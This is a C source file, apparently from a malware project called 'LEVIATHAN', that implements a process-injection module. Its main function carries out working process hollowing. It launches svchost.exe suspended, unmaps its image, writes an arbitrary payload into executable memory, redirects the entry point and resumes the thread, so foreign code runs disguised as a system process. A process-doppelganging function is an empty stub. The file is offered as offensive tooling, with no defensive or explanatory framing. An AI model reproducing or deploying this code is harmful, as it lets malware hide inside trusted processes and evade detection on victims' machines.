/*
 * LEVIATHAN — PROCESS INJECTION (Process Hollowing + Doppelganging)
 */

#include "../include/leviathan.h"

void inj_process_hollowing(u8 *payload, u32 size) {
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    wchar_t systemPath[MAX_PATH];

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    GetSystemDirectoryW(systemPath, MAX_PATH);
    wcscat(systemPath, L"\\svchost.exe");

    if (!CreateProcessW(systemPath, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi))
        return;

    CONTEXT ctx;
    ctx.ContextFlags = CONTEXT_FULL;
    GetThreadContext(pi.hThread, &ctx);

    u8 *base = NULL;
    SIZE_T readBytes;
    ReadProcessMemory(pi.hProcess, (LPCVOID)(ctx.Rdx + 16), &base, sizeof(base), &readBytes);

    typedef NTSTATUS (NTAPI *NtUnmapViewOfSection_t)(HANDLE, PVOID);
    NtUnmapViewOfSection_t NtUnmapViewOfSection =
        (NtUnmapViewOfSection_t)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtUnmapViewOfSection");
    if (NtUnmapViewOfSection) NtUnmapViewOfSection(pi.hProcess, base);

    void *remote = VirtualAllocEx(pi.hProcess, NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    WriteProcessMemory(pi.hProcess, remote, payload, size, NULL);
    WriteProcessMemory(pi.hProcess, (LPVOID)(ctx.Rdx + 16), &remote, sizeof(remote), NULL);
    ctx.Rcx = (DWORD64)remote;
    SetThreadContext(pi.hThread, &ctx);
    ResumeThread(pi.hThread);

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
}

void inj_doppelganging(u8 *payload, u32 size) {
    /* Process doppelganging via transactions — stub for cross-compile */
}
